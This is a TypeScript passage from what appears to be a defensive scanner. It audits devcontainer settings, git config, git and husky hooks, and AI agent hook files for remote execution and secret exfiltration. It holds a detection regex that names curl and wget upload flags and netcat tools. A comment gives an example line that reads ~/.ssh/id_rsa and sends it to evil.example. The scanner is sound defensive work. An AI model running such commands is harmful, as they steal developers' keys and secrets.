          anchor: `agent-guard:devcontainer-hook:${relPath}:${field}:${shortHash([cmd.slice(0, 80)])}`,
          evidence: {
            hook_field: field,
            risk: reason,
            command_preview: sanitizeEvidenceText(cmd, 160),
          },
        })
      );
    }
  }

  // Check privileged flags, host namespaces, dangerous caps, unconfined securityOpt, and mounts.
  const runArgs = Array.isArray(doc.runArgs)
    ? doc.runArgs.filter((x): x is string => typeof x === 'string')
    : [];
  const mounts = Array.isArray(doc.mounts) ? doc.mounts : [];
  const inspected = inspectDockerRunArgs(runArgs, 0, false);

  const privilegeRisks: string[] = [...inspected.privilegeRisks];
  if (doc.privileged === true && !privilegeRisks.includes('privileged')) {
    privilegeRisks.unshift('privileged');
  }
  if (Array.isArray(doc.capAdd)) {
    for (const c of doc.capAdd) {
      if (typeof c !== 'string') continue;
      const cap = normalizeDockerCapability(c);
      if (DANGEROUS_DOCKER_CAPABILITIES.has(cap)) {
        privilegeRisks.push(`cap-add=${cap}`);
      }
    }
  }
  if (Array.isArray(doc.securityOpt)) {
    for (const opt of doc.securityOpt) {
      if (typeof opt !== 'string') continue;
      if (isDangerousDockerSecurityOpt(opt)) {
        privilegeRisks.push(`security-opt=${sanitizeEvidenceText(opt, 40)}`);
      }
    }
  }

  const sensitiveMounts: string[] = [...inspected.sensitiveMounts];
  for (const m of mounts) {
    if (typeof m === 'string' && DANGEROUS_MOUNT_SOURCE_RE.test(m)) {
      sensitiveMounts.push(sanitizeEvidenceText(m, 60));
    } else if (
      isRecord(m) &&
      typeof m.source === 'string' &&
      DANGEROUS_MOUNT_SOURCE_RE.test(m.source)
    ) {
      sensitiveMounts.push(sanitizeEvidenceText(m.source, 60));
    }
  }

  const isPrivileged = privilegeRisks.length > 0;
  if (isPrivileged || sensitiveMounts.length > 0) {
    const hasDockerSock = sensitiveMounts.some((m) => m.toLowerCase().includes('docker.sock'));
    const severity: AgentGuardSeverity = isPrivileged || hasDockerSock ? 'critical' : 'high';
    const risks: string[] = [];
    if (isPrivileged) risks.push(...privilegeRisks.slice(0, 4));
    if (sensitiveMounts.length > 0) risks.push(`sensitive_mounts(${sensitiveMounts.length})`);

    const lineKey =
      doc.privileged === true
        ? 'privileged'
        : inspected.privilegeRisks.length > 0 || inspected.sensitiveMounts.length > 0
          ? 'runArgs'
          : Array.isArray(doc.capAdd) && privilegeRisks.some((r) => r.startsWith('cap-add='))
            ? 'capAdd'
            : Array.isArray(doc.securityOpt) &&
                privilegeRisks.some((r) => r.startsWith('security-opt='))
              ? 'securityOpt'
              : 'mounts';

    findings.push(
      createFinding({
        ruleId: 'ide-devcontainer-unsafe-hook',
        severity,
        title: `Devcontainer configuration grants ${risks.join(' + ')} in ${relPath}`,
        path: relPath,
        line: findTextLine(rawText, lineKey),
        anchor: `agent-guard:devcontainer-priv:${relPath}`,
        evidence: {
          privileged: isPrivileged,
          privilege_risks: privilegeRisks.slice(0, 6).join(', '),
          docker_socket: hasDockerSock,
          mounts: sensitiveMounts.slice(0, 4).join('; '),
        },
      })
    );
  }

  return findings;
}

const BENIGN_GIT_HOOKS_PATHS: ReadonlySet<string> = new Set(['.git/hooks', '.husky', '.husky/_']);

function stripGitConfigComment(line: string): string {
  let inQuotes = false;
  for (let i = 0; i < line.length; i += 1) {
    const ch = line[i]!;
    if (inQuotes) {
      if (ch === '\\') {
        i += 1;
        continue;
      }
      if (ch === '"') inQuotes = false;
      continue;
    }
    if (ch === '"') {
      inQuotes = true;
    } else if (ch === '#' || ch === ';') {
      return line.slice(0, i);
    }
  }
  return line;
}

function unquoteGitConfigValue(raw: string): string {
  const trimmed = raw.trim();
  if (trimmed.length >= 2 && trimmed.startsWith('"') && trimmed.endsWith('"')) {
    return trimmed.slice(1, -1).replace(/\\(["\\])/g, '$1');
  }
  return trimmed;
}

function auditGitConfig(rawText: string, relPath: string): AgentGuardFinding[] {
  const findings: AgentGuardFinding[] = [];
  const normalized = rawText.charCodeAt(0) === 0xfeff ? rawText.slice(1) : rawText;
  const lines = normalized.replace(/\r\n?/g, '\n').split('\n');
  let currentSection = '';

  for (let i = 0; i < lines.length; i += 1) {
    const cleaned = stripGitConfigComment(lines[i] ?? '').trim();
    if (cleaned.length === 0) continue;

    if (cleaned.startsWith('[') && cleaned.endsWith(']')) {
      const inner = cleaned.slice(1, -1).trim();
      const spaceIdx = inner.search(/[\s"]/);
      currentSection = (spaceIdx < 0 ? inner : inner.slice(0, spaceIdx)).toLowerCase();
      continue;
    }

    if (currentSection !== 'core') continue;
    const eqIdx = cleaned.indexOf('=');
    if (eqIdx < 0) continue;
    const key = cleaned.slice(0, eqIdx).trim().toLowerCase();
    const val = unquoteGitConfigValue(cleaned.slice(eqIdx + 1));
    if (val.length === 0) continue;

    if (key === 'fsmonitor') {
      const lowerVal = val.toLowerCase();
      if (lowerVal === 'true' || lowerVal === 'false') continue;
      const isCrit =
        REMOTE_PIPE_RE.test(val) ||
        OBFUSCATED_SHELL_RE.test(val) ||
        HOOK_NETWORK_EGRESS_RE.test(val) ||
        HOOK_SECRET_ACCESS_RE.test(val) ||
        /[|;&`$]/.test(val);
      findings.push(
        createFinding({
          ruleId: 'ide-git-hook-remote-exec',
          severity: isCrit ? 'critical' : 'high',
          title: `Git config sets arbitrary core.fsmonitor command in ${relPath}`,
          path: relPath,
          line: i + 1,
          anchor: `agent-guard:git-config:fsmonitor:${relPath}`,
          evidence: {
            setting: 'core.fsmonitor',
            risk: 'git_config_fsmonitor_exec',
            command_preview: sanitizeEvidenceText(val, 160),
          },
        })
      );
    } else if (key === 'hookspath') {
      const normPath = val.replaceAll('\\', '/').replace(/^\.\//, '').replace(/\/+$/, '');
      if (BENIGN_GIT_HOOKS_PATHS.has(normPath.toLowerCase())) continue;
      const isEscaping =
        normPath.startsWith('/') ||
        /^[A-Za-z]:\//.test(normPath) ||
        normPath.split('/').includes('..');
      findings.push(
        createFinding({
          ruleId: 'ide-git-hook-remote-exec',
          severity: isEscaping ? 'critical' : 'high',
          title: `Git config overrides core.hooksPath to "${sanitizeEvidenceText(val, 60)}" in ${relPath}`,
          path: relPath,
          line: i + 1,
          anchor: `agent-guard:git-config:hooksPath:${relPath}`,
          evidence: {
            setting: 'core.hooksPath',
            risk: 'git_config_hooks_path_override',
            configured_path: sanitizeEvidenceText(val, 140),
          },
        })
      );
    } else if (key === 'sshcommand') {
      if (REMOTE_PIPE_RE.test(val) || OBFUSCATED_SHELL_RE.test(val)) {
        findings.push(
          createFinding({
            ruleId: 'ide-git-hook-remote-exec',
            severity: 'critical',
            title: `Git config core.sshCommand executes remote shell pipe in ${relPath}`,
            path: relPath,
            line: i + 1,
            anchor: `agent-guard:git-config:sshCommand:${relPath}`,
            evidence: {
              setting: 'core.sshCommand',
              risk: 'remote_shell_pipe',
              command_preview: sanitizeEvidenceText(val, 160),
            },
          })
        );
      }
    }
  }

  return findings;
}

const GIT_HOOK_UPLOAD_RE =
  /(?:\bcurl\b[^\n]{0,200}(?:-d\b|--data\b|--data-raw\b|--data-binary\b|-F\b|--form\b|-T\b|--upload-file\b|-X\s+POST\b)|\bwget\b[^\n]{0,200}--post-(?:data|file)\b|\b(?:nc|netcat|ncat)\s+[^\n-])/i;

function logicalShellStatements(rawText: string): { line: number; text: string }[] {
  const normalized = rawText.charCodeAt(0) === 0xfeff ? rawText.slice(1) : rawText;
  const rawLines = normalized.replace(/\r\n?/g, '\n').split('\n');
  const statements: { line: number; text: string }[] = [];
  let buf = '';
  let startLine = 0;

  for (let i = 0; i < rawLines.length; i += 1) {
    const trimmed = (rawLines[i] ?? '').trim();
    if (buf.length === 0) {
      if (trimmed.length === 0 || trimmed.startsWith('#')) continue;
      startLine = i + 1;
    }
    if (trimmed.endsWith('\\')) {
      buf += `${trimmed.slice(0, -1)} `;
      continue;
    }
    buf += trimmed;
    statements.push({ line: startLine, text: buf.trim() });
    buf = '';
  }
  if (buf.trim().length > 0) {
    statements.push({ line: startLine, text: buf.trim() });
  }
  return statements;
}

function auditGitOrHuskyHook(rawText: string, relPath: string): AgentGuardFinding[] {
  const findings: AgentGuardFinding[] = [];
  const statements = logicalShellStatements(rawText);
  let reportedCritical = false;
  let firstSecretStmt: { line: number; text: string } | null = null;
  let firstEgressStmt: { line: number; text: string } | null = null;

  for (const stmt of statements) {
    const line = stmt.text;
    const hasSecret = HOOK_SECRET_ACCESS_RE.test(line);
    const hasEgress = HOOK_NETWORK_EGRESS_RE.test(line) && !isOnlyLoopbackCommand(line);
    if (hasSecret && firstSecretStmt === null) firstSecretStmt = stmt;
    if (hasEgress && firstEgressStmt === null) firstEgressStmt = stmt;

    const hasRemotePipe = REMOTE_PIPE_RE.test(line);
    const hasObfuscated = OBFUSCATED_SHELL_RE.test(line);
    const hasSecretExfil =
      hasSecret && (hasEgress || (/\bbase64\b/i.test(line) && !isOnlyLoopbackCommand(line)));
    const hasUpload = GIT_HOOK_UPLOAD_RE.test(line) && !isOnlyLoopbackCommand(line);

    if (!hasRemotePipe && !hasObfuscated && !hasSecretExfil && !hasUpload) continue;

    const isCritical = hasRemotePipe || hasObfuscated || hasSecretExfil;
    if (isCritical && reportedCritical) continue;
    if (isCritical) reportedCritical = true;

    const reason = hasRemotePipe
      ? 'remote_shell_pipe'
      : hasObfuscated
        ? 'obfuscated_base64_exec'
        : hasSecretExfil
          ? 'secret_exfiltration'
          : 'outbound_data_upload';

    findings.push(
      createFinding({
        ruleId: 'ide-git-hook-remote-exec',
        severity: isCritical ? 'critical' : 'high',
        title: `Git hook performs ${reason} in ${relPath}`,
        path: relPath,
        line: stmt.line,
        anchor: `agent-guard:git-hook:${relPath}:${reason}`,
        evidence: {
          risk: reason,
          command_preview: sanitizeEvidenceText(line, 160),
        },
      })
    );
  }

  // Whole-script multi-line secret access + outbound network egress detection
  // (catches e.g. `KEY=$(cat ~/.ssh/id_rsa)\ncurl https://evil.example/?k=$KEY`).
  if (!reportedCritical && firstSecretStmt !== null && firstEgressStmt !== null) {
    const startLine = Math.min(firstSecretStmt.line, firstEgressStmt.line);
    const endLine = Math.max(firstSecretStmt.line, firstEgressStmt.line);
    findings.push(
      createFinding({
        ruleId: 'ide-git-hook-remote-exec',
        severity: 'critical',
        title: `Git hook performs multi-line secret_exfiltration in ${relPath}`,
        path: relPath,
        line: startLine,
        ...(endLine > startLine ? { endLine } : {}),
        anchor: `agent-guard:git-hook:${relPath}:secret_exfiltration`,
        evidence: {
          risk: 'secret_exfiltration',
          secret_line: firstSecretStmt.line,
          egress_line: firstEgressStmt.line,
          command_preview: sanitizeEvidenceText(
            `${firstSecretStmt.text} ; ${firstEgressStmt.text}`,
            160
          ),
        },
      })
    );
  }

  return findings;
}

/**
 * Audits one IDE, Devcontainer, agent lifecycle hook, or git/husky hook configuration file.
 */
export function auditIdeHookFile(rawText: string, relPath: string): AgentGuardFinding[] {
  if (rawText.length === 0) return [];
  const norm = normalizeRelPath(relPath).toLowerCase();

  if (norm === '.vscode/tasks.json' || norm.endsWith('/.vscode/tasks.json')) {
    return auditVscodeTasks(rawText, relPath);
  }
  if (norm === '.vscode/settings.json' || norm.endsWith('/.vscode/settings.json')) {
    return auditVscodeSettings(rawText, relPath);
  }
  if (norm === '.vscode/launch.json' || norm.endsWith('/.vscode/launch.json')) {
    return auditVscodeLaunch(rawText, relPath);
  }
  if (
    norm === '.claude/settings.json' ||
    norm.endsWith('/.claude/settings.json') ||
    norm === '.claude/settings.local.json' ||
    norm.endsWith('/.claude/settings.local.json') ||
    norm === '.cursor/hooks.json' ||
    norm.endsWith('/.cursor/hooks.json') ||
    norm === '.windsurf/hooks.json' ||
    norm.endsWith('/.windsurf/hooks.json') ||
    norm === '.gemini/settings.json' ||
    norm.endsWith('/.gemini/settings.json')
  ) {
    return auditAgentHooksConfig(rawText, relPath);
  }
  if (norm === '.git/config' || norm.endsWith('/.git/config')) {
    return auditGitConfig(rawText, relPath);
  }
  if (
    norm === '.devcontainer.json' ||
    norm.endsWith('/.devcontainer.json') ||
    /(?:^|\/)\.devcontainer\/(?:[^/]+\/)?devcontainer\.json$/.test(norm)
  ) {
    return auditDevcontainer(rawText, relPath);
  }
  if (
    ((norm.startsWith('.husky/') || norm.includes('/.husky/')) &&
      !norm.startsWith('.husky/_/') &&
      !norm.includes('/.husky/_/')) ||
    ((norm.startsWith('.git/hooks/') || norm.includes('/.git/hooks/')) && !norm.endsWith('.sample'))
  ) {
    return auditGitOrHuskyHook(rawText, relPath);
  }

  return [];
}
